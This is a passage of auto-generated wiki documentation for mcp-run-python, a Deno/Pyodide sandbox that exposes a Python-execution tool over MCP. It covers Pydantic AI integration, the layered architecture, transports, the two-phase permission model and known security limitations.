The direct integration provides the foundation for Pydantic AI integration. When using Pydantic AI ([#3.4](#3.4)), you still use `async_prepare_deno_env`, but pass the `DenoEnv` to `MCPServerStdio` instead of managing the MCP client yourself:

```python
# Direct Integration
async with async_prepare_deno_env('stdio') as deno_env:
    async with stdio_client(...) as (read, write):
        async with ClientSession(read, write) as session:
            # Manual tool calls

# Pydantic AI Integration  
async with async_prepare_deno_env('stdio') as deno_env:
    server = MCPServerStdio('deno', args=deno_env.args, cwd=deno_env.cwd)
    agent = Agent(..., toolsets=[server])
    # Agent manages tool calls
```

**Sources**: [examples/direct.py:14-28](), [README.md:107-118]()

### vs. CLI Usage

| Aspect | Direct Integration | CLI ([#3.2](#3.2)) |
|--------|-------------------|-------------------|
| Entry Point | Python API | Command-line binary |
| Environment Control | Programmatic | Command-line flags |
| Integration | Embedded in code | Separate process |
| Dependency Specification | Python list | CLI argument |

**Sources**: [mcp_run_python/main.py:131-154](), [README.md:36-51]()

---

## Synchronous Alternative

A synchronous version `prepare_deno_env` is also available at [mcp_run_python/main.py:68-128](). It has the same signature (minus `async`) and behavior, but uses blocking I/O. The async version wraps the synchronous version using `asyncio.run_in_executor`.

The relationship between the two functions:

```mermaid
graph LR
    Sync["prepare_deno_env<br/>(sync context manager)"]
    Async["async_prepare_deno_env<br/>(async context manager)"]
    Asyncify["_asyncify helper<br/>(runs in thread pool)"]
    
    Async --> Asyncify
    Asyncify --> Sync
    
    Note1["Synchronous I/O<br/>subprocess.Popen"]
    Note2["Async wrapper<br/>asyncio.run_in_executor"]
    
    Sync -.-> Note1
    Asyncify -.-> Note2
```

**Sources**: [mcp_run_python/main.py:68-128](), [mcp_run_python/main.py:131-154](), [mcp_run_python/main.py:204-205]()

---

# Page: Pydantic AI Integration

# Pydantic AI Integration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [examples/pydantic_ai_ex.py](examples/pydantic_ai_ex.py)

</details>



This page documents how to integrate `mcp-run-python` with [Pydantic AI](https://ai.pydantic.dev/) agents to provide Python code execution capabilities. This integration uses the `MCPServerStdio` class from Pydantic AI to spawn `mcp-run-python` as a subprocess and expose its `run_python_code` tool to AI agents.

For information about other usage patterns, see [Code Sandbox API](#4.1), [CLI Usage](#4.2), and [Direct MCP Client Integration](#4.3). For details on the underlying MCP server implementation, see [MCP Server Implementation](#6.4).

## Integration Overview

Pydantic AI integration follows a subprocess-based pattern where the AI agent spawns `mcp-run-python` as a child process and communicates via stdio transport. The agent treats the MCP server's tools as its own capabilities, allowing language models to execute Python code through natural language requests.

```mermaid
graph TB
    Agent["Agent<br/>(pydantic_ai.Agent)"]
    MCPServerStdio["MCPServerStdio<br/>(pydantic_ai.mcp)"]
    UVX["uvx subprocess"]
    CLI["mcp-run-python CLI<br/>(_cli.py)"]
    DenoServer["Deno MCP Server<br/>(main.ts)"]
    RunPythonTool["run_python_code tool"]
    
    Agent -->|"toolsets=[server]"| MCPServerStdio
    MCPServerStdio -->|"spawns"| UVX
    UVX -->|"executes"| CLI
    CLI -->|"starts stdio mode"| DenoServer
    DenoServer -->|"registers"| RunPythonTool
    RunPythonTool -.->|"available to"| Agent
    
    Agent -->|"LLM generates tool call"| RunPythonTool
    RunPythonTool -->|"executes code via"| DenoServer
```

Sources: [examples/pydantic_ai_ex.py:1-19](), [README.md:75-103]()

## Basic Pattern with uvx

The simplest integration uses `uvx` to execute `mcp-run-python` directly without installing it as a dependency. This approach is suitable for quick prototyping and scenarios where you want to use the latest published version.

### Configuration

```python
from pydantic_ai import Agent
from pydantic_ai.mcp import MCPServerStdio

server = MCPServerStdio(
    'uvx',
    args=['mcp-run-python@latest', 'stdio'],
    timeout=10
)
agent = Agent('claude-3-5-haiku-latest', toolsets=[server])
```

| Parameter | Value | Purpose |
|-----------|-------|---------|
| `'uvx'` | Command | Uses uvx to run the package without installation |
| `args[0]` | `'mcp-run-python@latest'` | Package specifier with version constraint |
| `args[1]` | `'stdio'` | Specifies stdio transport mode (see [CLI Usage](#4.2)) |
| `timeout` | `10` | Seconds to wait for server initialization |
| `toolsets` | `[server]` | Makes server's tools available to agent |

Sources: [README.md:79-82](), [examples/pydantic_ai_ex.py:4-6]()

### Usage Example

```python
async def main():
    async with agent:
        result = await agent.run('How many days between 2000-01-01 and 2025-03-18?')
    print(result.output)
```

The agent lifecycle follows this sequence:

```mermaid
sequenceDiagram
    participant Code as "User Code"
    participant Agent as "agent"
    participant Server as "MCPServerStdio"
    participant Process as "uvx subprocess"
    participant LLM as "Language Model"
    
    Code->>Agent: "async with agent"
    Agent->>Server: "async __aenter__()"
    Server->>Process: "spawn: uvx mcp-run-python@latest stdio"
    Process-->>Server: "MCP capabilities"
    Server-->>Agent: "tools registered"
    
    Code->>Agent: "run(prompt)"
    Agent->>LLM: "system prompt + available tools"
    LLM-->>Agent: "tool call: run_python_code"
    Agent->>Server: "call_tool(name, args)"
    Server->>Process: "MCP request"
    Process-->>Server: "MCP response with result"
    Server-->>Agent: "tool result"
    Agent->>LLM: "tool result in context"
    LLM-->>Agent: "final response"
    Agent-->>Code: "result"
    
    Code->>Agent: "exit async context"
    Agent->>Server: "async __aexit__()"
    Server->>Process: "terminate subprocess"
```

Sources: [examples/pydantic_ai_ex.py:9-13](), [README.md:94-98]()

## Advanced Pattern with async_prepare_deno_env

For production use or when you need dependency management, use `async_prepare_deno_env` to prepare the Deno environment before spawning the server. This approach provides control over dependencies and uses a locally installed package version.

### Configuration with Dependency Management

```python
from pydantic_ai import Agent
from pydantic_ai.mcp import MCPServerStdio
from mcp_run_python import async_prepare_deno_env

async def main():
    async with async_prepare_deno_env('stdio', deps=['numpy', 'pandas']) as deno_env:
        server = MCPServerStdio(
            'deno',
            args=deno_env.args,
            cwd=deno_env.cwd,
            timeout=10
        )
        agent = Agent('claude-3-5-haiku-latest', toolsets=[server])
        async with agent:
            result = await agent.run('Calculate mean of [1,2,3,4,5] using numpy')
        print(result.output)
```

### DenoEnv Structure

The `async_prepare_deno_env` function returns a `DenoEnv` object:

| Attribute | Type | Description |
|-----------|------|-------------|
| `args` | `list[str]` | Command-line arguments for `deno run` |
| `cwd` | `Path` | Working directory with prepared environment |

The environment preparation follows a two-phase process (see [Dependency Management](#6.2)):

```mermaid
graph LR
    PrepareCall["async_prepare_deno_env<br/>(mode, deps)"]
    TempDir["Temporary Directory<br/>Creation"]
    CopyFiles["Copy deno/src/*.ts<br/>and deno.json"]
    Phase1["Phase 1 Subprocess<br/>deno run --allow-write"]
    InstallDeps["Install deps via<br/>micropip"]
    Phase2Env["DenoEnv<br/>(args, cwd)"]
    
    PrepareCall --> TempDir
    TempDir --> CopyFiles
    CopyFiles --> Phase1
    Phase1 --> InstallDeps
    InstallDeps --> Phase2Env
    
    Phase2Env -.->|"used by"| MCPServerStdio
```

Sources: [README.md:129-140](), [README.md:143-145]()

## MCPServerStdio Integration Architecture

The integration leverages Pydantic AI's `MCPServerStdio` class to manage the subprocess lifecycle and MCP protocol communication.

### Component Mapping

```mermaid
graph TB
    subgraph "Pydantic AI Space"
        Agent["Agent"]
        Toolsets["agent.toolsets"]
        MCPServerStdio["MCPServerStdio"]
    end
    
    subgraph "Process Boundary"
        Stdio["stdio transport<br/>(pipes)"]
    end
    
    subgraph "mcp-run-python Space"
        CLI["_cli.py:cli_logic()"]
        Main["main.py:run_mcp_server()"]
        DenoServer["main.ts:McpServer"]
        Tool["run_python_code<br/>tool handler"]
    end
    
    Agent --> Toolsets
    Toolsets --> MCPServerStdio
    MCPServerStdio -->|"stdin/stdout"| Stdio
    Stdio -->|"pipes"| CLI
    CLI --> Main
    Main -->|"spawns"| DenoServer
    DenoServer --> Tool
    Tool -.->|"registered as"| Toolsets
```

Sources: [examples/pydantic_ai_ex.py:1-19](), [README.md:75-103]()

### Timeout Considerations

The `timeout` parameter in `MCPServerStdio` controls how long to wait for server initialization. The initialization sequence includes:

1. Python subprocess spawn (near-instant)
2. Deno subprocess spawn from Python (~100-500ms)
3. Pyodide initialization (~500-2000ms depending on system)
4. MCP capability negotiation (~50-100ms)

Recommended timeout values:

| Scenario | Timeout | Reason |
|----------|---------|--------|
| Local development | `10s` | Accounts for cold Pyodide initialization |
| Production (warm) | `5s` | Pyodide typically cached |
| With dependencies | `30s+` | Dependency installation can be slow |

## Instrumentation and Observability

Pydantic AI integrates with [Logfire](https://logfire.pydantic.dev/) for observability. The integration automatically traces MCP calls when instrumentation is enabled:

```python
import logfire

logfire.configure()
logfire.instrument_mcp()      # Traces MCP protocol calls
logfire.instrument_pydantic_ai()  # Traces agent execution

server = MCPServerStdio('uvx', args=['mcp-run-python@latest', 'stdio'], timeout=10)
agent = Agent('claude-3-5-haiku-latest', toolsets=[server])
```

Instrumentation captures:
- MCP initialization handshake
- Tool schema registration
- Individual `run_python_code` tool calls
- Code execution duration and results
- Error traces with full context

Sources: [README.md:84-88](), [README.md:122-126]()

## Example: Date Calculation Agent

The canonical example demonstrates an agent calculating date differences using Python's `datetime` module:

```python
from pydantic_ai import Agent
from pydantic_ai.mcp import MCPServerStdio

server = MCPServerStdio('uvx', args=['mcp-run-python@latest', 'stdio'], timeout=10)
agent = Agent('claude-3-5-haiku-latest', toolsets=[server])

async def main():
    async with agent:
        result = await agent.run('How many days between 2000-01-01 and 2025-03-18?')
    print(result.output)
    # Output: There are 9,208 days between January 1, 2000, and March 18, 2025.
```

### Execution Flow

```mermaid
sequenceDiagram
    participant User
    participant Agent
    participant LLM
    participant MCP as "MCPServerStdio"
    participant Server as "mcp-run-python"
    
    User->>Agent: "How many days between..."
    Agent->>LLM: "prompt + tools schema"
    
    Note over LLM: "Decides to use<br/>run_python_code"
    
    LLM-->>Agent: "tool_call: run_python_code"
    Agent->>MCP: "call_tool(run_python_code, {code: ...})"
    MCP->>Server: "MCP request"
    
    Note over Server: "Executes Python:<br/>from datetime import datetime<br/>d1 = datetime(2000,1,1)<br/>d2 = datetime(2025,3,18)<br/>(d2-d1).days"
    
    Server-->>MCP: "result: 9208"
    MCP-->>Agent: "tool result"
    Agent->>LLM: "tool result in context"
    
    Note over LLM: "Formats natural<br/>language response"
    
    LLM-->>Agent: "There are 9,208 days..."
    Agent-->>User: "result.output"
```

Sources: [examples/pydantic_ai_ex.py:9-13](), [README.md:94-98](), [README.md:134-136]()

## Development vs Production Usage

### Development Pattern

Using `uv run` for local development with editable install:

```python
server = MCPServerStdio('uv', args=['run', 'mcp-run-python', 'stdio'], timeout=10)
```

This pattern:
- Uses the local development version
- Requires `mcp-run-python` in project dependencies
- Faster iteration during development
- Uses `uv run` which handles virtual environment activation

Sources: [examples/pydantic_ai_ex.py:4]()

### Production Pattern

Using `uvx` for production with version pinning:

```python
server = MCPServerStdio('uvx', args=['mcp-run-python@latest', 'stdio'], timeout=10)
# or with specific version
server = MCPServerStdio('uvx', args=['mcp-run-python@0.1.0', 'stdio'], timeout=10)
```

This pattern:
- No dependency installation required
- Version pinning for reproducibility
- Isolated from project dependencies
- Uses `uvx` which creates temporary environments

Sources: [examples/pydantic_ai_ex.py:5](), [README.md:90]()

## Error Handling

Errors in the integration can occur at multiple layers:

| Error Source | Example | Handling |
|--------------|---------|----------|
| Server spawn failure | Deno not installed | `MCPServerStdio` raises exception during `__aenter__` |
| Server initialization timeout | Slow Pyodide load | Times out after `timeout` seconds |
| Code execution error | Syntax error in generated code | Tool returns error result to LLM |
| Server crash | OOM in Pyodide | `MCPServerStdio` detects broken pipe, agent can retry |

The agent context manager ensures cleanup even on exceptions:

```python
async def main():
    try:
        async with agent:
            result = await agent.run(prompt)
    except Exception as e:
        # Server subprocess automatically terminated
        # Temporary directory cleaned up if using async_prepare_deno_env
        print(f"Error: {e}")
```

## Limitations and Security Considerations

When using Pydantic AI integration, be aware of security limitations documented in [Security Model and Known Limitations](#7.1):

1. **JavaScript Execution**: Python code can execute arbitrary JavaScript in the Deno runtime
2. **Runtime Tainting**: Malicious code can modify the Pyodide runtime for subsequent executions
3. **Memory Exhaustion**: No effective memory limits in the Deno/Pyodide stack
4. **File System Access**: Code can access files readable by the Deno process

For production use, consider:
- Running in isolated containers with resource limits
- Using the stateless HTTP transport for better isolation (see [CLI Usage](#4.2))
- Implementing request rate limiting
- Monitoring memory usage at the container level
- Using the successor project [Monty](https://github.com/pydantic/monty) for better security

Sources: [README.md:19-35]()

---

# Page: Architecture

# Architecture

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [mcp_run_python/main.py](mcp_run_python/main.py)

</details>



This document explains the multi-layer architecture of `mcp-run-python`, covering how the system bridges Python, Deno, and WebAssembly environments to provide sandboxed Python code execution via the Model Context Protocol. For detailed information about specific components, see subsections: [System Overview](#5.1), [Python Orchestration Layer](#5.2), [Deno/TypeScript Runtime](#5.3), [Communication Transports](#5.4), and [MCP Protocol Integration](#5.5).

## Architectural Overview

`mcp-run-python` uses a three-layer architecture that separates concerns across different runtime environments:

```mermaid
graph TB
    subgraph Layer1["Python Layer (mcp_run_python)"]
        CLI["_cli.py<br/>CLI Entry Point"]
        MainPy["main.py<br/>prepare_deno_env()<br/>async_prepare_deno_env()"]
        Sandbox["code_sandbox.py<br/>code_sandbox()<br/>CodeSandbox class"]
    end
    
    subgraph Layer2["Deno Runtime (deno/src/)"]
        MainTs["main.ts<br/>createServer()<br/>runStdio()<br/>runStreamableHttp()"]
        RunCodeTs["runCode.ts<br/>RunCode class<br/>run() method"]
        PrepEnvCode["prepareEnvCode.ts<br/>Inlined Python installer"]
    end
    
    subgraph Layer3["Pyodide Execution"]
        PyodideRuntime["Pyodide<br/>loadPyodide()<br/>runPythonAsync()"]
        Micropip["micropip<br/>install()"]
    end
    
    CLI -->|"spawns subprocess"| MainPy
    Sandbox -->|"uses"| MainPy
    MainPy -->|"subprocess.Popen()<br/>deno run noop"| MainTs
    MainPy -->|"subprocess.run()<br/>deno run stdio/http"| MainTs
    
    MainTs -->|"instantiates"| RunCodeTs
    RunCodeTs -->|"loadPyodide()"| PyodideRuntime
    RunCodeTs -->|"preparePyEnv()"| PrepEnvCode
    PrepEnvCode -->|"executes via Pyodide"| Micropip
    
    PyodideRuntime -->|"executes"| UserCode["User Python Code"]
    
    style Layer1 fill:#f9f9f9
    style Layer2 fill:#f0f0f0
    style Layer3 fill:#e8e8e8
```

**Sources:** [mcp_run_python/main.py:1-214](), [mcp_run_python/deno/src/main.ts:1-357](), [mcp_run_python/deno/src/runCode.ts:1-200]()

### Layer Responsibilities

| Layer | Runtime | Primary Components | Responsibility |
|-------|---------|-------------------|----------------|
| **Python Layer** | CPython | `main.py`, `code_sandbox.py`, `_cli.py` | Environment setup, subprocess orchestration, simplified APIs |
| **Deno Runtime** | Deno (TypeScript) | `main.ts`, `runCode.ts` | MCP protocol server, Pyodide management, result formatting |
| **Execution Environment** | Pyodide (WASM) | Pyodide runtime, micropip | Sandboxed Python execution, package installation |

**Sources:** [mcp_run_python/main.py:1-214](), [mcp_run_python/deno/src/main.ts:20-59]()

## Two-Phase Execution Model

The system uses a two-phase initialization pattern for security and performance:

```mermaid
sequenceDiagram
    participant Python as "main.py"
    participant TempDir as "Temporary Directory"
    participant DenoInstall as "Deno Process (noop)"
    participant DenoRun as "Deno Process (stdio/http)"
    participant Pyodide as "Pyodide Runtime"
    
    rect rgb(245, 245, 245)
        Note over Python,Pyodide: Phase 1: Environment Preparation
        Python->>TempDir: "tempfile.mkdtemp()"
        Python->>TempDir: "shutil.copytree(deno/)"
        Python->>DenoInstall: "subprocess.Popen(['deno', 'run',<br/>'--allow-write=./node_modules',<br/>'noop', '--deps=...'])"
        DenoInstall->>Pyodide: "loadPyodide()"
        DenoInstall->>Pyodide: "micropip.install(packages)"
        Pyodide-->>DenoInstall: "Packages installed"
        DenoInstall-->>Python: "Exit code 0"
    end
    
    rect rgb(250, 250, 250)
        Note over Python,Pyodide: Phase 2: Code Execution
        Python->>DenoRun: "subprocess.run(['deno', 'run',<br/>'--allow-read=./node_modules',<br/>'{mode}'])"
        DenoRun->>DenoRun: "createServer()"
        DenoRun->>DenoRun: "StdioServerTransport or<br/>StreamableHTTPServerTransport"
        
        loop "For each code execution request"
            DenoRun->>Pyodide: "runPythonAsync(code)"
            Pyodide-->>DenoRun: "result + stdout/stderr"
            DenoRun-->>DenoRun: "asXml() or asJson()"
        end
    end
    
    rect rgb(245, 245, 245)
        Note over Python,Pyodide: Phase 3: Cleanup
        Python->>DenoRun: "terminate"
        Python->>TempDir: "shutil.rmtree()"
    end
```

**Sources:** [mcp_run_python/main.py:76-137](), [mcp_run_python/main.py:165-178](), [mcp_run_python/main.py:180-206]()

### Phase 1: Environment Preparation

The `prepare_deno_env()` function [mcp_run_python/main.py:76-137]() performs:

1. **Temporary Directory Creation**: Creates a temporary directory via `tempfile.mkdtemp()` [mcp_run_python/main.py:104]()
2. **Deno Files Copy**: Copies `deno/` directory to temp location using `shutil.copytree()` [mcp_run_python/main.py:108]()
3. **Dependency Installation**: Spawns a Deno subprocess with write permissions [mcp_run_python/main.py:112]():
   - Uses `--allow-write=./node_modules` flag
   - Runs `main.ts` with `noop` command [mcp_run_python/deno/src/main.ts:42-45]()
   - Calls `installDeps()` which invokes `RunCode.run()` [mcp_run_python/deno/src/main.ts:305-315]()
   - Pyodide downloads and installs packages via micropip

### Phase 2: Code Execution

After dependencies are installed, a second Deno subprocess runs with **read-only** permissions to `node_modules` [mcp_run_python/main.py:189-194](). This subprocess:

1. **Starts MCP Server**: Calls `createServer()` [mcp_run_python/deno/src/main.ts:64-125]() which:
   - Instantiates `RunCode` [mcp_run_python/deno/src/main.ts:65]()
   - Creates `McpServer` with metadata [mcp_run_python/deno/src/main.ts:66-77]()
   - Registers `run_python_code` tool [mcp_run_python/deno/src/main.ts:93-123]()

2. **Handles Execution Requests**: Each MCP tool call triggers [mcp_run_python/deno/src/main.ts:105-122]():
   - `runCode.run()` with code and global variables
   - Pyodide executes via `runPythonAsync()`
   - Results formatted as XML or JSON [mcp_run_python/deno/src/main.ts:120]()

### Phase 3: Cleanup

The context manager ensures cleanup via `finally` block [mcp_run_python/main.py:135-136]():
- Subprocess terminated (implicit on context exit)
- Temporary directory removed with `shutil.rmtree()`

**Sources:** [mcp_run_python/main.py:76-137](), [mcp_run_python/deno/src/main.ts:20-125]()

## Communication Architecture

The system supports three transport mechanisms, all converging on the same MCP server:

```mermaid
graph TB
    subgraph Interfaces["User Interfaces"]
        CodeSandboxAPI["code_sandbox()<br/>async context manager"]
        DirectClient["Direct MCP Client<br/>mcp.Client SDK"]
        CLIAPI["CLI<br/>uvx mcp-run-python"]
    end
    
    subgraph Transports["Transport Layer"]
        StdioTransport["StdioServerTransport<br/>Process pipes<br/>stdin/stdout/stderr"]
        HTTPStateful["StreamableHTTPServerTransport<br/>stateful=True<br/>Session management"]
        HTTPStateless["StreamableHTTPServerTransport<br/>stateless=True<br/>No session state"]
    end
    
    subgraph Server["MCP Server"]
        McpServerInstance["McpServer<br/>registerTool('run_python_code')"]
    end
    
    CodeSandboxAPI -->|"spawns subprocess<br/>Popen(['deno', 'stdio'])"| StdioTransport
    DirectClient -->|"mcp.Client(stdio=...)"| StdioTransport
    DirectClient -->|"mcp.Client(streamableHttp=...)"| HTTPStateful
    CLIAPI -->|"mode='stdio'"| StdioTransport
    CLIAPI -->|"mode='streamable_http'"| HTTPStateful
    CLIAPI -->|"mode='streamable_http_stateless'"| HTTPStateless
    
    StdioTransport --> McpServerInstance
    HTTPStateful --> McpServerInstance
    HTTPStateless --> McpServerInstance
    
    style StdioTransport fill:#f0f0f0
    style HTTPStateful fill:#f5f5f5
    style HTTPStateless fill:#fafafa
```

**Sources:** [mcp_run_python/code_sandbox.py:1-100](), [mcp_run_python/deno/src/main.ts:28-38](), [mcp_run_python/deno/src/main.ts:174-291]()

### Transport Implementation Details

| Transport | Entry Point | Use Case | Session State | Server-to-Client Notifications |
|-----------|-------------|----------|---------------|-------------------------------|
| **stdio** | `runStdio()` [mcp_run_python/deno/src/main.ts:296-300]() | Local subprocess | Implicit (process lifetime) | Yes |
| **streamable_http** | `createStatefulHttpServer()` [mcp_run_python/deno/src/main.ts:214-291]() | Remote server, stateful sessions | Explicit via `mcp-session-id` header | Yes |
| **streamable_http_stateless** | `createStatelessHttpServer()` [mcp_run_python/deno/src/main.ts:181-212]() | Remote server, simple deployment | None (new server per request) | No |

**Sources:** [mcp_run_python/deno/src/main.ts:174-300]()

### Stateful HTTP Session Management

The stateful HTTP mode [mcp_run_python/deno/src/main.ts:214-291]() maintains a session registry:

```typescript
const transports: { [sessionId: string]: StreamableHTTPServerTransport } = {}
```

Sessions are created on initialization requests [mcp_run_python/deno/src/main.ts:254-270]():
- `isInitializeRequest(body)` checks for new session
- `randomUUID()` generates session ID [mcp_run_python/deno/src/main.ts:257]()
- Transport stored in `transports` object [mcp_run_python/deno/src/main.ts:260]()

**Sources:** [mcp_run_python/deno/src/main.ts:214-291]()

## Type System and Serialization Boundaries

The architecture crosses multiple language boundaries, requiring careful type management:

```mermaid
graph LR
    subgraph Python["Python Types"]
        RunSuccess["RunSuccess<br/>TypedDict<br/>status, output, return_value"]
        RunError["RunError<br/>TypedDict<br/>status, output, error"]
    end
    
    subgraph Boundary["Serialization Layer"]
        JSON["JSON via<br/>pydantic_core.to_json()"]
        XML["XML via<br/>asXml()"]
    end
    
    subgraph TypeScript["TypeScript Types"]
        RunResult["RunResult type<br/>status: 'success'|'error'"]
        PyodideInterface["PyodideInterface<br/>loadPyodide()<br/>runPythonAsync()"]
    end
    
    subgraph MCP["MCP Protocol"]
        ToolSchema["ToolSchema<br/>inputSchema: z.object({})<br/>TextContent output"]
    end
    
    RunSuccess -->|"serialized via"| JSON
    RunError -->|"serialized via"| JSON
    JSON -->|"parsed in"| TypeScript
    
    RunResult -->|"formatted via"| XML
    XML -->|"embedded in"| ToolSchema
    
    style Boundary fill:#f0f0f0
```

**Sources:** [mcp_run_python/deno/src/runCode.ts:1-200](), [mcp_run_python/deno/src/main.ts:93-123]()

### Key Type Definitions

**Python Side** [mcp_run_python/deno/src/runCode.ts:10-35]():
- `RunSuccess`: TypedDict with `status='success'`, `output`, `return_value`
- `RunError`: TypedDict with `status='error'`, `output`, `error`

**TypeScript Side** [mcp_run_python/deno/src/runCode.ts:37-48]():
- `CodeFile`: Interface with `name` and `content` properties
- `RunResult`: Union type of success/error results
- Result formatting functions: `asXml()`, `asJson()` [mcp_run_python/deno/src/runCode.ts:198-216]()

**MCP Protocol** [mcp_run_python/deno/src/main.ts:98-103]():
- Tool input schema defined with Zod: `python_code: z.string()`, `global_variables: z.record(z.string(), z.any())`
- Tool output: `TextContent` wrapping XML or JSON string

**Sources:** [mcp_run_python/deno/src/runCode.ts:10-48](), [mcp_run_python/deno/src/main.ts:93-123]()

## Build-Time Code Generation

A critical architectural feature is the embedding of Python code into TypeScript at build time:

```mermaid
graph LR
    PrepEnvPy["build/prepare_env.py<br/>Python installer script"]
    BuildScript["build/build.py<br/>Inliner script"]
    PrepEnvTs["deno/src/prepareEnvCode.ts<br/>TypeScript constant"]
    RunCodeTs["deno/src/runCode.ts<br/>Uses prepareEnvCode"]
    
    PrepEnvPy -->|"read by"| BuildScript
    BuildScript -->|"generates"| PrepEnvTs
    PrepEnvTs -->|"imported by"| RunCodeTs
    
    style BuildScript fill:#f0f0f0
```

The `build.py` script [build/build.py:1-50]() reads `prepare_env.py` and embeds it as a string literal in `prepareEnvCode.ts`. This allows the Deno runtime to have self-contained dependency installation code without external file dependencies.

At runtime, `RunCode.run()` executes this embedded Python code via Pyodide [mcp_run_python/deno/src/runCode.ts:100-120]() to install packages using micropip.

**Sources:** [build/build.py:1-50](), [mcp_run_python/deno/src/runCode.ts:100-120]()

## Security Architecture

The two-phase execution model provides security isolation:

1. **Phase 1 (Write Phase)**: Deno has `--allow-write=./node_modules` [mcp_run_python/main.py:170]()
   - Only used for dependency installation
   - Process terminates after installation
   
2. **Phase 2 (Read-Only Phase)**: Deno has `--allow-read=./node_modules` [mcp_run_python/main.py:192]()
   - User code cannot modify installed packages
   - Optional `--allow-net` flag [mcp_run_python/main.py:189-190]()

3. **WebAssembly Isolation**: Pyodide runs in WASM environment
   - No direct filesystem access
   - No direct system call access
   - Network access controlled by Deno

**Note**: See [Security Model and Known Limitations](#7.1) for critical security vulnerabilities that led to project retirement.

**Sources:** [mcp_run_python/main.py:165-206](), [README.md:19-35]()

## Entry Points and Usage Patterns

The system provides multiple entry points for different use cases:

| Entry Point | File | Function | Use Case |
|-------------|------|----------|----------|
| CLI | `_cli.py` | `cli_logic()` | Command-line usage, AI agent integration |
| Python API | `code_sandbox.py` | `code_sandbox()` | Embedded Python applications |
| Direct MCP | `main.py` | `prepare_deno_env()`, `async_prepare_deno_env()` | Custom MCP client integration |
| Deno Direct | `main.ts` | `main()` | Direct Deno execution (development) |

**Sources:** [mcp_run_python/_cli.py:1-80](), [mcp_run_python/code_sandbox.py:1-100](), [mcp_run_python/main.py:1-214]()

---

For detailed information about specific architectural layers and components, see:
- [System Overview](#5.1) - High-level component relationships
- [Python Orchestration Layer](#5.2) - Environment preparation and subprocess management
- [Deno/TypeScript Runtime](#5.3) - MCP server and Pyodide integration
- [Communication Transports](#5.4) - stdio, HTTP stateful/stateless details
- [MCP Protocol Integration](#5.5) - Tool schema and protocol implementation

---

# Page: System Overview

# System Overview

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [mcp_run_python/deno/src/main.ts](mcp_run_python/deno/src/main.ts)
- [mcp_run_python/main.py](mcp_run_python/main.py)
- [pyproject.toml](pyproject.toml)

</details>



## Purpose and Scope

This document provides a high-level overview of the `mcp-run-python` system architecture, explaining how the Python orchestration layer, Deno runtime, MCP protocol, and Pyodide execution environment work together to provide sandboxed Python code execution.

For detailed information about specific components:
- Python layer implementation: see [Python Orchestration Layer](#5.2)
- Deno/TypeScript runtime details: see [Deno/TypeScript Runtime](#5.3)
- Transport mechanisms: see [Communication Transports](#5.4)
- MCP protocol specifics: see [MCP Protocol Integration](#5.5)

## Architecture Layers

The `mcp-run-python` system consists of four distinct layers that bridge the Python and JavaScript ecosystems while providing secure code execution through WebAssembly isolation.

```mermaid
graph TB
    subgraph "Layer 1: Python Orchestration"
        CLI["_cli.py<br/>cli() function"]
        MainPy["main.py<br/>run_mcp_server()<br/>prepare_deno_env()<br/>async_prepare_deno_env()"]
        Sandbox["code_sandbox.py<br/>code_sandbox()<br/>CodeSandbox class"]
    end
    
    subgraph "Layer 2: Deno Runtime"
        MainTS["main.ts<br/>main()<br/>createServer()<br/>runStdio()<br/>runStreamableHttp()"]
        RunCode["runCode.ts<br/>RunCode class<br/>run() method"]
        PrepEnv["prepare_env.py<br/>Embedded Python script"]
    end
    
    subgraph "Layer 3: MCP Protocol"
        McpServer["McpServer<br/>from @modelcontextprotocol/sdk"]
        Transport["StdioServerTransport<br/>StreamableHTTPServerTransport"]
        Tool["run_python_code tool<br/>registered handler"]
    end
    
    subgraph "Layer 4: Execution Environment"
        Pyodide["Pyodide<br/>Python 3.13 in WASM"]
        Micropip["micropip<br/>Package installer"]
        UserCode["User Python Code"]
    end
    
    CLI --> MainPy
    Sandbox --> MainPy
    MainPy -->|"spawns subprocess"| MainTS
    MainTS --> McpServer
    MainTS --> RunCode
    RunCode --> PrepEnv
    McpServer --> Transport
    McpServer --> Tool
    Tool --> RunCode
    RunCode --> Pyodide
    Pyodide --> Micropip
    Pyodide --> UserCode
```

**Sources:** [mcp_run_python/main.py](), [mcp_run_python/deno/src/main.ts](), [mcp_run_python/deno/src/runCode.ts](), [mcp_run_python/code_sandbox.py](), [mcp_run_python/_cli.py]()

### Layer 1: Python Orchestration

The Python layer serves as the entry point and orchestrator. It provides three main interfaces:

| Component | File | Key Functions | Purpose |
|-----------|------|---------------|---------|
| CLI | `_cli.py` | `cli()` | Command-line interface for running server |
| Main API | `main.py` | `run_mcp_server()`, `prepare_deno_env()`, `async_prepare_deno_env()` | Environment preparation and subprocess management |
| Sandbox API | `code_sandbox.py` | `code_sandbox()`, `CodeSandbox` class | Simplified async context manager for code execution |

**Sources:** [mcp_run_python/_cli.py](), [mcp_run_python/main.py:1-214](), [mcp_run_python/code_sandbox.py]()

### Layer 2: Deno Runtime

The Deno runtime implements the MCP server and manages Pyodide execution:

| Component | File | Key Entities | Purpose |
|-----------|------|--------------|---------|
| Server Entry | `main.ts` | `main()`, `createServer()` | Parses arguments, creates MCP server instances |
| Execution Engine | `runCode.ts` | `RunCode` class, `run()` method | Manages Pyodide lifecycle and code execution |
| Dependency Installer | `prepare_env.py` | Python script embedded in TypeScript | Installs packages via micropip |

**Sources:** [mcp_run_python/deno/src/main.ts:20-59](), [mcp_run_python/deno/src/runCode.ts](), [build/prepare_env.py]()

### Layer 3: MCP Protocol

The Model Context Protocol layer handles structured communication between clients and the server:

- **McpServer**: Core server implementation from `@modelcontextprotocol/sdk`
- **Transports**: `StdioServerTransport` for stdio mode, `StreamableHTTPServerTransport` for HTTP modes
- **Tool Registration**: The `run_python_code` tool is registered with input schema and handler

**Sources:** [mcp_run_python/deno/src/main.ts:64-125]()

### Layer 4: Execution Environment

Pyodide provides the isolated Python runtime:

- **Pyodide**: Python 3.13 compiled to WebAssembly
- **micropip**: Pure Python package installer that works in Pyodide
- **User Code**: Executes in the WebAssembly sandbox with controlled permissions

**Sources:** [mcp_run_python/deno/src/runCode.ts]()

## Component Interaction Flow

The following diagram shows how a typical code execution request flows through the system:

```mermaid
sequenceDiagram
    participant User
    participant Python["Python Layer<br/>(main.py)"]
    participant DenoProc1["Deno Process 1<br/>(Install Phase)"]
